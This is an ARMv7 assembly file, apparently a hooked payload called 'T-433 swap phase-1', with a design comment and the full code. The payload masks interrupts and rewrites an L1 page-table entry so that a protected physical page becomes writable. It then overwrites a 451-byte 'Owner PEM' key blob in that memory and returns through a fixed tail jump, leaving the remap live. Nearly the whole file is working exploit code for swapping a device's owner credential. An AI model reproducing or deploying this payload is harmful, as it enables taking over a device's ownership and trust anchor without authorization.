/* T-433 swap phase-1 (ARM state). Design steps 1-6.
 * Counter guard + CPSR save/mask + pre-checks + record + one-bit STR
 * remap + maintenance + 451B write (split blob) + PoC
 * clean. Ends PoC-clean with the remap LIVE (phase-2 restores).
 * REQ header (32B) at HDR_VA 0x40E4EAC8 (OBJ0 front gap): [0]=magic,
 * [4]=PA, [8]=expected L1, [12]=451. Owner PEM (451B) split — part1
 * (336B) at PLACE 0x40E4E900 (spans that never touch OUT), part2
 * (115B) at OUT spare 0x40E4EB40. Neither touches the OUT status /
 * CPSR / slot words ([0xEB18,0xEB3C)) and neither overlaps the REQ
 * header, so no pre-write store lands in [REQ+20,REQ+471).
 * OUT 0x40E4EB00: +0x24 status, +0x28 CPSR, +0x30 slot, +0x38 MVA.
 * Touches r0-r3 only (ir OUT, lr unused here).
 * No BL (proven-payload pattern). Tail 0x4005B8C4.
 */
    .text
    .arch armv7-a
    .syntax unified
read_start:
    ldr ip, =0x40E4EB00
    str r0, [ip, #0x18]
    str r1, [ip, #0x1C]
    ldr r3, [ip, #0x20]
    add r3, r3, #1
    str r3, [ip, #0x20]
    ldr r2, =0x5A5A0001
    cmp r3, r2
    bne exit_tail_nocpsr
    mrs r3, cpsr
    str r3, [ip, #0x28]
    orr r3, r3, #0xC0
    msr cpsr, r3
    ldr r0, =0x40E4EAC8
    ldr r1, [r0]
    ldr r2, =0x53573433
    cmp r1, r2
    bne refuse_e
    ldr r1, [r0, #4]
    ldr r3, [r0, #12]
    movw r2, #451
    cmp r3, r2
    bne refuse_e
    movw r2, #0xFFF
    and r3, r1, r2
    cmp r3, #0
    beq low12_ok
    movw r2, #0x33E
    cmp r3, r2
    bne refuse_e
low12_ok:
    lsr r2, r1, #20
    movw r3, #0x784
    subs r2, r2, r3
    cmp r2, #0x78
    bhs refuse_e
    add r2, r2, r3
    lsl r3, r2, #20
    str r3, [ip, #0x38]
    lsl r2, r2, #2
    ldr r3, =0x3F004000
    add r3, r3, r2
    str r3, [ip, #0x30]
    movw r2, #0xFFF
    bic r3, r1, r2
    add r3, r3, #0x100000
    movw r2, #451
    add r2, r1, r2
    cmp r2, r3
    bhi refuse_e
    ldr r2, [ip, #0x30]
    ldr r2, [r2]
    ldr r1, [r0, #8]
    cmp r2, r1
    bne refuse_e
    str r2, [ip, #0x34]
    ldr r2, [ip, #0x38]
    ldr r1, =0x15406
    orr r2, r2, r1
    ldr r1, [ip, #0x30]
    str r2, [r1]
    ldr r2, [ip, #0x38]
    ldr r3, [ip, #0x30]
    mcr p15, 0, r3, c7, c11, 1
    mcr p15, 0, r3, c7, c10, 4
    mcr p15, 0, r2, c8, c7, 1
    mcr p15, 0, r2, c7, c10, 4
    mcr p15, 0, r2, c7, c1, 0
    /* write part1 (336B) + part2 (115B), count-down */
    ldr r1, [r0, #4]
    ldr r2, =0x40E4E900
    movw r3, #336
write1:
    ldrb r0, [r2], #1
    strb r0, [r1], #1
    subs r3, r3, #1
    bne write1
    adds r2, r2, #0xF0
    movw r3, #115
write2:
    ldrb r0, [r2], #1
    strb r0, [r1], #1
    subs r3, r3, #1
    bne write2
    movw r3, #451
    subs r1, r1, r3
    movw r3, #0xFFF
    and r2, r1, r3
    cmp r2, #0
    beq clean_r40
    bic r1, r1, r3
    add r1, r1, #0x300
    mov r3, #9
    b clean_loop
clean_r40:
    mov r3, #8
clean_loop:
    mcr p15, 0, r1, c7, c14, 1
    add r1, r1, #64
    subs r3, r3, #1
    bne clean_loop
    mcr p15, 0, r1, c7, c10, 4
    mcr p15, 0, r1, c7, c1, 0
    mov r3, #1
    str r3, [ip, #0x24]
    b exit_tail
refuse_e: mov r3, #0xE1
    str r3, [ip, #0x24]
    b exit_tail
exit_tail:
    ldr r3, [ip, #0x28]
    msr cpsr, r3
    b exit_common
exit_tail_nocpsr:
    b exit_common
exit_common:
    ldr r1, [ip, #0x1C]
    ldr r0, [ip, #0x18]
    ldr pc, =0x4005B8C4
